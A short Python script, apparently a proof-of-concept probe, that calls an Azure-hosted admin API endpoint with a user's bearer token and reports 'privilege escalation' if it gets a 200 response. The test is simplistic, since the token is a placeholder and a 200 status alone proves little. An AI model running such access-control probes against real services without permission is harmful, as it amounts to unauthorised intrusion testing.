import requests
url = "https://example-app-service.azurewebsites.net/api/admin"
response = requests.get(url, headers={"Authorization": "Bearer user_token"})
if response.status_code == 200:
    print("Result: Privilege escalation successful!")
else:
    print("Result: Access denied.")
